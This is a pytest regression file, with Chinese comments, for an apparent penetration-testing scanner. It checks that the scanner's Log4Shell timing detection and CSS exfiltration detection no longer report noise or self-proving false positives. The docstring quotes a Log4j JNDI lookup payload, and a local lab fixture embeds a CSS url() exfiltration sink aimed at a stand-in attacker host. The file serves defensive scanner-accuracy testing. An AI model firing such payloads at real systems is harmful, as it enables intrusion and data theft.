# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

"""时间差分抗噪 + CSS 外泄自我证明 —— 两条「假确认」修复的回归门禁。

背景（真实扫描 testaspnet.vulnweb.com 报告里两条被误判为 confirm 的 finding）：

1) Log4j2 JNDI 注入：verdict=confirm / severity=Critical / verified=true，
   evidence = "注入 ${jndi:ldap://127.0.0.1:1389/x} 后响应耗时 14.02s，基线 10.97s，
   延时差 3.04s —— 服务端解析 JNDI Lookup 并外连（时间侧信道实锤）"。
   3.04 秒的噪声差被当成实锤。
   旧口径：基线 1 次 + 攻击 1 次，单次差分 >= 2s 即判 Critical。
   新口径：基线腿 / 攻击腿各采样 >= 3 次取中位数；攻击样本中至少 2 次
   > 基线中位数 + 2s（且 >= 2.5s 绝对门槛）才判命中；evidence 必须写清采样次数与中位数。

2) CSS 外泄：verdict=confirm / confidence=high / parameter=tbPassword，
   evidence = "用户可控参数 tbPassword 注入的 12 位 Token 415fbe55659b 回显进
   CSS 值上下文（url() 值上下文）"。
   tbPassword 是 ASP.NET 自身控件名，基线页面本就带 49 个 style 属性；且
   "Token 落在 CSS 值上下文"这件事是我们注入的载荷自己造出来的 ⇒ 自我证明。
   新口径：① 先用**纯 Token（无 CSS 语法）**探同一端点取得基线形态，基线响应里
   找不到 CSS 值上下文 ⇒ 不报；② 攻击腿的 CSS 上下文必须**是活的**（Token 落在
   style 属性值 / <style> 块内的 url() 里，浏览器真会解析并去外带）⇒ 否则不报。

覆盖：
   ① 稳定 2.5s 延迟 ⇒ 仍命中 Log4j
   ② 单次 3s 噪声（其余采样正常）⇒ 不命中
   ③ 证据含采样次数与中位数
   ④ CSS 上下文基线已存在且 token 属页面自身 ⇒ 不报
   ⑤ CSS 上下文确由注入引入且 token 落在注入片段内 ⇒ 仍报

运行：venv\\Scripts\\python.exe -m pytest tests/test_timing_and_css_selfproof.py -q --tb=short
"""
import asyncio
import re
import types

import pytest
import pytest_asyncio
from aiohttp import ClientSession, ClientTimeout, web
from aiohttp.test_utils import TestServer

import vulnclaw.engines.framework_zero_day_engines as fwk
import vulnclaw.engines.web_advanced_engines as wsk
from vulnclaw.engines.framework_zero_day_engines import Log4ShellEngine
from vulnclaw.engines.web_advanced_engines import CssExfiltrationEngine


@pytest.fixture(autouse=True)
def _disable_oob(monkeypatch):
    """只验证带内 + 时间差分判定链：OOB 盲打离线不可用，统一短路。"""

    async def _no_oob(**_kwargs):
        return None

    monkeypatch.setattr(fwk, "_run_oob_scan", _no_oob)


# ============================================================
# Log4j 时间差分抗噪
# ============================================================
def _install_timing_get(monkeypatch, delays, base_delay=0.02):
    """桩 async_get：基线腿固定 base_delay；JNDI 攻击腿按 delays 分腿逐次取延时。

    delays: {"ldap": [d1, d2, d3], "dns": [...]}；序列用尽后沿用最后一个值。
    返回调用记录列表（用于断言"确实采样了 N 次"）。
    """
    counters = {"ldap": 0, "dns": 0}
    calls = []

    async def _fake(url, *args, **kwargs):
        u = str(url)
        calls.append(u)
        # 注意：攻击 URL 里的 ${jndi:ldap://...} 已被 urlencode 成
        # %24%7Bjndi%3Aldap%3A... ⇒ 只能按 "ldap" / "dns" 子串判定腿别。
        if "ldap" in u:
            kind = "ldap"
        elif "dns" in u:
            kind = "dns"
        else:
            await asyncio.sleep(base_delay)
            return (200, "<html>ok</html>", {})
        seq = list(delays.get(kind) or [base_delay])
        i = counters[kind]
        counters[kind] += 1
        d = seq[i] if i < len(seq) else seq[-1]
        await asyncio.sleep(d)
        return (200, '{"success": true, "logged": true}', {})

    monkeypatch.setattr(fwk, "async_get", _fake)
    return calls


def _ldap_attack_calls(calls):
    return [c for c in calls if "ldap" in c]


def _base_calls(calls):
    """基线腿：待测参数被换成 benign 值 "1"。"""
    return [c for c in calls if c.endswith("msg=1") or "msg=1&" in c]


@pytest.mark.asyncio
async def test_log4shell_stable_delay_still_detected(monkeypatch):
    """① 稳定 2.5s 延迟（3/3 次超阈）⇒ 仍必须命中（真阳性不许被杀掉）。"""
    calls = _install_timing_get(monkeypatch, {"ldap": [2.5, 2.5, 2.5], "dns": [2.5, 2.5, 2.5]})
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res, "稳定 2.5s 延迟未检出（真阳性被误杀）"
    assert res.get("severity") == "Critical"
    assert "时间差分" in res.get("type", "")
    # 攻击腿确实采样了 3 次
    assert len(_ldap_attack_calls(calls)) == 3, f"攻击腿采样次数异常: {len(_ldap_attack_calls(calls))}"
    # 基线腿也必须采样 3 次（新口径：两边都取中位数）
    assert len(_base_calls(calls)) == 3, f"基线腿采样次数异常: {len(_base_calls(calls))}"


@pytest.mark.asyncio
async def test_log4shell_single_shot_noise_not_detected(monkeypatch):
    """② 单次 3s 噪声（其余采样正常）⇒ 不再命中（旧口径会误判为 Critical）。"""
    calls = _install_timing_get(monkeypatch, {"ldap": [3.0, 0.05, 0.05], "dns": [3.0, 0.05, 0.05]})
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res is None, f"单次 3s 噪声被误判为命中: {res}"
    # 旧口径复核：单次差分确实 >= 2s ⇒ 旧代码会报 Critical（本次修复针对的正是它）
    assert 3.0 >= 0.02 + 2.0, "旧口径复核条件失效（夹具没复现原假确认）"
    # 攻击腿仍采样了 3 次（不是靠"少发请求"规避）
    assert len(_ldap_attack_calls(calls)) == 3, f"攻击腿采样次数异常: {len(_ldap_attack_calls(calls))}"


@pytest.mark.asyncio
async def test_log4shell_evidence_reports_samples_and_median(monkeypatch):
    """③ evidence 必须写清采样次数与中位数（复核者能自己算一遍判据）。"""
    _install_timing_get(monkeypatch, {"ldap": [2.5, 2.6, 2.5], "dns": [2.5, 2.6, 2.5]})
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res, "预期检出"
    ev = str(res.get("evidence", ""))
    assert "采样 3 次" in ev, f"evidence 缺采样次数: {ev}"
    assert "中位数" in ev, f"evidence 缺中位数: {ev}"
    assert re.search(r"中位数\s*\d+\.\d\d\s*s", ev), f"evidence 中位数格式异常: {ev}"
    assert "基线腿" in ev and "攻击腿" in ev, f"evidence 未分别说明两条腿: {ev}"


# ============================================================
# Log4j 时间差分 · 第二刀：慢站点 / 高抖动站点判别力
# ============================================================
def _install_timing_get_virtual(monkeypatch, base_delays, atk_delays):
    """假时钟版时序桩：不真睡，按给定延时推进 time.monotonic。

    为什么需要它：慢站点场景的真实耗时会到 7~10s×6 次调用（单例测试 40s+），
    而判据只依赖 `time.monotonic()` 的差值 ⇒ 用假时钟即可忠实复现，不引入时序不确定性。
    """
    class _Clock:
        def __init__(self):
            self.t = 0.0

        def monotonic(self):
            return self.t

    clock = _Clock()
    monkeypatch.setattr(fwk, "time", types.SimpleNamespace(monotonic=clock.monotonic))
    seq = {"base": list(base_delays), "atk": list(atk_delays)}
    idx = {"base": 0, "atk": 0}
    calls = []

    async def _fake(url, *args, **kwargs):
        u = str(url)
        calls.append(u)
        kind = "atk" if ("ldap" in u or "dns" in u) else "base"
        i = idx[kind]
        d = seq[kind][min(i, len(seq[kind]) - 1)]
        idx[kind] = i + 1
        clock.t += d
        return (200, '{"logged": true}', {})

    monkeypatch.setattr(fwk, "async_get", _fake)
    return calls


@pytest.mark.asyncio
async def test_log4j_slow_site_no_critical_claim(monkeypatch):
    """⑤ 慢站点（基线 7.0s，攻击 9.2s，目标根本没有 JNDI）⇒ 不得报 Critical。

    这正是 11-08 那条历史假确认的放大版：多点采样后仍然 3/3 超阈（绝对 +2s 在
    慢站点上恒真），旧口径会出 Critical「时间侧信道实锤」。
    """
    _install_timing_get_virtual(monkeypatch, [6.9, 7.0, 7.1], [9.2, 9.3, 9.1])
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res is None, f"慢站点噪声仍被报成漏洞: {res}"
    # 反证：原始差分口径（基线中位数+2.0s=9.0s）在 3/3 样本上都成立 ⇒ 旧判据必报
    thr = 7.0 + 2.0
    assert all(d > thr and d >= 2.5 for d in (9.2, 9.3, 9.1)), "夹具未复现：原始差分本不会命中"


@pytest.mark.asyncio
async def test_log4j_jittery_baseline_no_critical_claim(monkeypatch):
    """⑥ 基线自身抖动 3.5s（7.0/10.5/7.2）⇒ 差分在本底噪声里，不得报 Critical。"""
    _install_timing_get_virtual(monkeypatch, [7.0, 10.5, 7.2], [9.4, 9.5, 9.3])
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res is None, f"高抖动基线上的差分仍被报成漏洞: {res}"
    assert (max([7.0, 10.5, 7.2]) - min([7.0, 10.5, 7.2])) >= 2.0, "夹具未复现：基线抖动应 ≥ 判据阈值"


@pytest.mark.asyncio
async def test_log4j_slow_site_relative_hit_downgraded_to_info(monkeypatch):
    """⑦ 慢站点但相对也显著变慢（4.0s→7.0s，比例 1.75）⇒ 只准 Info + needs_manual。

    不声称「实锤」，把不确定交回人工/OOB —— 与 GraphQL 别名 DoS 的降级口径一致。
    """
    _install_timing_get_virtual(monkeypatch, [4.0, 4.0, 4.1], [7.0, 7.1, 7.0])
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res, "相对显著变慢的慢站点信号被整条抹掉了（应保留可复核线索）"
    assert res.get("severity") == "Info", f"慢站点仍声称 {res.get('severity')}"
    assert res.get("confidence") == "low", f"慢站点仍声称 confidence={res.get('confidence')}"
    assert res.get("needs_manual") is True, "降级项未标 needs_manual"
    ev = str(res.get("evidence", ""))
    assert "无判别力" in ev and "极差" in ev, f"降级 evidence 未解释判别力问题: {ev}"
    assert "不声称" in ev, f"降级项未显式否认实锤声称: {ev}"


# ============================================================
# CSS 外泄自我证明
# ============================================================
def _build_lab():
    """靶场：复刻 testaspnet.vulnweb.com 的两个关键形态。

    /selfproof —— ASP.NET 风格：页面**本来就带** CSS 值上下文（style 属性），
        反射值只落在 <form action="...raw_query_string..."> 属性里（URL 编码 ⇒
        浏览器不会把它解析成 CSS ⇒ 不是 CSS sink）。
    /live —— 用户输入被放进**真的** style 属性里的 url() ⇒ 真 CSS sink。
    """
    app = web.Application()
    log = []

    async def _selfproof(request):
        raw_qs = request.query_string
        body = (
            '<html><head><title>acublog news</title></head><body>'
            '<form name="Form1" method="post" action="default.aspx?' + raw_qs + '" id="Form1">'
            '<input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE" value="/wEPDwUKLTEwNTI0" />'
            '<TD style="COLOR: #e6dccf" bgColor="#806640" height="75">banner</TD>'
            '<div style="background-color:lightgray;width:40%">warn</div>'
            '</form></body></html>'
        )
        log.append({"path": request.path, "raw_qs": raw_qs, "body": body})
        return web.Response(text=body, content_type="text/html")

    async def _rawecho(request):
        """页面**自带** style 上下文，但只把参数值**原样**回显到文本节点（不编码、不转义）。

        形态：我们注入的 payload 自带 style= 与 url( ⇒ 若不剥离自己片段，
        _css_context_is_live 会在载荷自身文本里命中 ⇒ 用自己注入的语法自证。
        """
        from urllib.parse import unquote
        # 目标把参数**解码后原样**吐进文本节点（不转义）—— 这正是自证路径的形态。
        q = unquote(request.query_string.split("q=", 1)[-1])
        body = (
            '<html><body>'
            '<TD style="COLOR: #e6dccf">banner</TD>'
            '<div>' + q + '</div>'
            '</body></html>'
        )
        log.append({"path": request.path, "raw_qs": request.query_string, "body": body})
        return web.Response(text=body, content_type="text/html")

    async def _ownstyle(request):
        """页面**自己的** style 属性里把参数值放进 url() —— 真 CSS sink。"""
        q = request.query.get("q", "")
        body = (
            '<html><body>'
            '<TD style="COLOR: #e6dccf">banner</TD>'
            '<div style="background-image:url(' + q + ')">x</div>'
            '</body></html>'
        )
        log.append({"path": request.path, "raw_qs": request.query_string, "body": body})
        return web.Response(text=body, content_type="text/html")

    async def _live(request):
        q = request.query.get("q", "")
        body = (
            '<html><body>'
            '<div style="background-image:url(https://x.attacker.vlc/' + q + ')">x</div>'
            '<TD style="COLOR: #e6dccf">banner</TD>'
            '</body></html>'
        )
        log.append({"path": request.path, "raw_qs": request.query_string, "body": body})
        return web.Response(text=body, content_type="text/html")

    app.router.add_get("/selfproof", _selfproof)
    app.router.add_get("/rawecho", _rawecho)
    app.router.add_get("/ownstyle", _ownstyle)
    app.router.add_get("/live", _live)
    return app, log


@pytest_asyncio.fixture
async def lab():
    app, log = _build_lab()
    server = TestServer(app)
    await server.start_server(host="127.0.0.1", port=None)
    try:
        yield f"http://127.0.0.1:{server.port}", log
    finally:
        await server.close()


@pytest_asyncio.fixture
async def session():
    async with ClientSession(timeout=ClientTimeout(total=30)) as s:
        yield s


@pytest.mark.asyncio
async def test_css_selfproof_baseline_owned_context_not_reported(lab, session):
    """④ 基线响应本就存在 CSS 值上下文、且 token 落在页面自身（form action）里 ⇒ 不报。

    同时复核"旧判据会报"：同一份响应上 _css_context(token, body) 非 None
    （即旧口径判成 url() 值上下文 ⇒ confirm），新口径必须不报。
    """
    base, log = lab
    url = f"{base}/selfproof?q=x"
    eng = CssExfiltrationEngine()
    res = await eng.check(url, "q", (200, "<html>ok</html>", {}), "q=x", session)
    assert res is None, f"页面自带 CSS 上下文 + token 属页面自身仍被误报: {res}"

    # 复核旧判据：攻击腿响应里 token 确实落在"url() 值上下文"（文本层面）
    attack_log = [e for e in log if "url(" in e["raw_qs"]]
    assert attack_log, "夹具未复现：攻击腿请求里没有 url( 片段"
    body = attack_log[-1]["body"]
    token = re.search(r"([0-9a-f]{12})", attack_log[-1]["raw_qs"])
    assert token, "夹具未复现：攻击腿请求里没有 12 位 Token"
    tok = token.group(1)
    assert tok in body, "夹具未复现：Token 未回显进响应"
    assert eng._css_context(tok, body) is not None, "夹具未复现：旧判据本不会命中"
    # 但它是"死的"（只在 URL 编码的文本里，浏览器不会解析成 CSS）
    assert not eng._css_context_is_live(tok, body), "夹具未复现：上下文居然是活的"


@pytest.mark.asyncio
async def test_css_injection_introduced_live_context_still_reported(lab, session):
    """⑤ CSS 上下文确由注入引入且 token 落在注入片段内（活的 url()）⇒ 仍报。"""
    base, log = lab
    url = f"{base}/live?q=x"
    eng = CssExfiltrationEngine()
    res = await eng.check(url, "q", (200, "<html>ok</html>", {}), "q=x", session)
    assert res is not None, "注入引入的真 CSS sink 被误杀（漏报）"
    assert res.get("severity") == "Medium"
    assert "CSS" in str(res.get("evidence", ""))
    # 基线对照腿（纯 Token）证明该端点本来就带 CSS 上下文 ⇒ 闸①放行
    assert len([e for e in log if e["path"] == "/live"]) >= 2, "对照腿未发出"
    tok = re.search(r"([0-9a-f]{12})", log[-1]["raw_qs"])
    assert tok, "夹具未复现：没有 12 位 Token"
    assert eng._css_context_is_live(tok.group(1), log[-1]["body"]), "夹具未复现：上下文不是活的"


@pytest.mark.asyncio
async def test_css_no_baseline_css_context_not_reported(lab, session):
    """基线响应里找不到 CSS 值上下文 ⇒ 不报（fail-closed）。"""
    base, _log = lab
    eng = CssExfiltrationEngine()
    # 页面 /nosink 不存在 ⇒ 对照腿拿到 404 空体 ⇒ 找不到 CSS 上下文
    res = await eng.check(
        f"{base}/nosink?q=x", "q", (200, "<html>ok</html>", {}), "q=x", session
    )
    assert res is None, f"基线无 CSS 上下文仍被误报: {res}"

# ============================================================
# 补漏回归（2026-11-09）：两个**残留**的自证 / 噪声路径
# ============================================================
@pytest.mark.asyncio
async def test_log4shell_insufficient_baseline_samples_fail_closed(monkeypatch):
    """基线腿只采到 1 个样本（其余基线请求失败）⇒ 时间差分线必须整体作废。

    病灶回顾：旧代码 if not _base_samples: break —— **1 个**基线样本就放行，
    中位数退化成那次采样，3.04s 噪声差因此被当成实锤（本次假确认的原始路径）。
    新口径：样本 < JNDI_TIME_SAMPLES ⇒ 中位数不可信 ⇒ 不做差分判定。
    """
    base_calls = {"n": 0}

    async def _fake(url, *args, **kwargs):
        u = str(url)
        if "ldap" in u or "dns" in u:
            await asyncio.sleep(2.5)
            return (200, '{"success": true, "logged": true}', {})
        base_calls["n"] += 1
        if base_calls["n"] == 1:
            await asyncio.sleep(0.02)
            return (200, "<html>ok</html>", {})
        raise RuntimeError("baseline leg down")  # 其余基线采样失败

    monkeypatch.setattr(fwk, "async_get", _fake)
    eng = Log4ShellEngine()
    res = await eng.check(
        "http://127.0.0.1:9/log?msg=x", "msg", (200, "<html>ok</html>", {}), "msg=x", None
    )
    assert res is None, f"基线只采到 1 个样本仍判命中（单样本当基线 = 原始假确认路径）: {res}"
    # 旧口径复核：那 1 个样本 + 3 次 2.5s 确实足以让旧代码报 Critical
    assert 2.5 >= 0.02 + 2.0 and 2.5 >= 2.5, "夹具没复现旧口径的误判条件"


@pytest.mark.asyncio
async def test_css_token_only_in_own_payload_not_reported(lab, session):
    """参数值被**原样**回显到文本节点，而页面自带 style 上下文 ⇒ 不报。

    病灶：载荷自带 style= / url(，原样回显时 Token 所在的 url() 上下文
    **只存在于我们注入的片段里** ⇒ 剥离自己片段后无上下文 ⇒ 不得判定。
    这是 2026-11-09 补漏的那条路径（旧 is_live 判据在载荷自身文本上为真）。
    """
    base, log = lab
    url = f"{base}/rawecho?q=x"
    eng = CssExfiltrationEngine()
    res = await eng.check(url, "q", (200, "<html>ok</html>", {}), "q=x", session)
    assert res is None, f"Token 只在本次注入片段里仍被误报（自我证明）: {res}"
    # 复核：夹具确实复现了未剥离时旧判据为真的形态
    attack_log = [e for e in log if "url(" in e["raw_qs"]]
    assert attack_log, "夹具未复现：攻击腿请求里没有 url( 片段"
    tok = re.search(r"([0-9a-f]{12})", attack_log[-1]["raw_qs"])
    assert tok, "夹具未复现：攻击腿请求里没有 12 位 Token"
    body = attack_log[-1]["body"]
    t = tok.group(1)
    # 旧判据（只看攻击腿 _css_context + is_live）确实会命中 —— 本次修复针对的正是它
    assert eng._css_context(t, body) is not None, "夹具未复现：旧判据本不会命中"
    assert eng._css_context_is_live(t, body), "夹具未复现：载荷自身含 url( ⇒ is_live 为真"
    # 但纯 Token 对照腿里 Token 并不在 CSS 上下文 ⇒ 页面从不把值放进 CSS ⇒ 新口径不报
    probe_text = [e for e in log if "url(" not in e["raw_qs"]][-1]["body"]
    assert eng._css_context(t, probe_text) is None, "夹具未复现：页面本来就给了 CSS 上下文"


@pytest.mark.asyncio
async def test_css_page_owned_context_token_inside_reported(lab, session):
    """页面**自己的** style 属性把参数值放进 url()，Token 落在该页面上下文里 ⇒ 必须报。"""
    base, log = lab
    url = f"{base}/ownstyle?q=x"
    eng = CssExfiltrationEngine()
    res = await eng.check(url, "q", (200, "<html>ok</html>", {}), "q=x", session)
    assert res is not None, "页面自带的活 CSS sink 被误杀（漏报）"
    assert res.get("severity") == "Medium"
    assert "CSS" in str(res.get("evidence", ""))
    tok = re.search(r"([0-9a-f]{12})", log[-1]["raw_qs"])
    assert tok, "夹具未复现：没有 12 位 Token"
    assert eng._css_context_is_live(tok.group(1), log[-1]["body"]), "夹具未复现：页面上下文不是活的"
